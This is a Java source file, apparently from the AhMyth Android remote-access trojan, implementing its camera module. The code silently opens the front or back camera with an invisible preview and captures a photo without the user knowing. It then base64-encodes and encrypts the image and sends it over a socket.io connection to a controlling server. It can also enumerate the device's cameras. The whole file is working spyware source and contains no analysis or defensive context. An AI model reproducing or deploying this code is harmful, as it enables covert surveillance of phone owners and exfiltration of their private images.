package ahmyth.mine.king.ahmyth;


import android.content.Context;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.hardware.Camera.PictureCallback;
import android.hardware.Camera.Parameters;

import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;


public class CameraManager {

    public static final int FACING_BACK = 0;
    public static final int FACING_FRONT = 1;

    private Context context ;
    private Camera camera;


    public CameraManager(Context context) {
        this.context = context;
    }

    /**
     * v2 one-shot snap: find the camera with the given facing and take a photo.
     * No need to enumerate cameras first.
     */
    public static void snapByFacing(Context context, int facing) {
        try {
            int id = -1;
            int n = Camera.getNumberOfCameras();
            for (int i = 0; i < n; i++) {
                Camera.CameraInfo info = new Camera.CameraInfo();
                Camera.getCameraInfo(i, info);
                if (info.facing == facing) { id = i; break; }
            }
            if (id == -1 && n > 0) id = 0; // fallback: first camera
            if (id >= 0)
                new CameraManager(context).startUp(id);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }


    public void startUp(int cameraID){
                camera = Camera.open(cameraID);
                Parameters parameters = camera.getParameters();
                camera.setParameters(parameters);
                try{
                    camera.setPreviewTexture(new SurfaceTexture(0));
                    camera.startPreview();
                } catch (Exception e) {
                    e.printStackTrace();
                }

                camera.takePicture(null, null, new PictureCallback() {
                    @Override
                    public void onPictureTaken(byte[] data, Camera camera) {
                        releaseCamera();
                        sendPhoto(data);
                    }
                });
    }


    private void sendPhoto(byte [] data){

        try {

            Bitmap bitmap = BitmapFactory.decodeByteArray(data, 0, data.length);
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, 60, bos);
            JSONObject object = new JSONObject();
            object.put("image",true);
            // v2: base64 payload inside the encrypted envelope
            object.put("buffer" , SecurityManager.bytesToB64(bos.toByteArray()));
            io.socket.client.Socket s = IOSocket.getInstance().getIoSocket();
            if (s != null && s.connected())
                s.emit("x0000ca", SecurityManager.enc(object.toString()));


        } catch (JSONException e) {
            e.printStackTrace();
        }

    }

    private void releaseCamera(){
        if (camera != null) {
            camera.stopPreview();
            camera.release();
            camera = null;
        }
    }

    public JSONObject findCameraList() {

        if (!context.getPackageManager().hasSystemFeature(PackageManager.FEATURE_CAMERA)) {
            return null;
        }





        try {
            JSONObject cameras = new JSONObject();
            JSONArray list = new JSONArray();
            cameras.put("camList",true);

            // Search for available cameras
            int numberOfCameras = Camera.getNumberOfCameras();
            for (int i = 0; i < numberOfCameras; i++) {
                Camera.CameraInfo info = new Camera.CameraInfo();
                Camera.getCameraInfo(i, info);
                if (info.facing == Camera.CameraInfo.CAMERA_FACING_FRONT) {
                    JSONObject jo = new JSONObject();
                    jo.put("name", "Front");
                    jo.put("id", i);
                    list.put(jo);
                }
                else if (info.facing == Camera.CameraInfo.CAMERA_FACING_BACK){
                    JSONObject jo = new JSONObject();
                    jo.put("name", "Back");
                    jo.put("id", i);
                    list.put(jo);
                }
                else {
                    JSONObject jo = new JSONObject();
                    jo.put("name", "Other");
                    jo.put("id", i);
                    list.put(jo);
                }
            }

            cameras.put("list" , list);
            return cameras;

        } catch (JSONException e) {
            e.printStackTrace();
        }

        return null;

    }





}
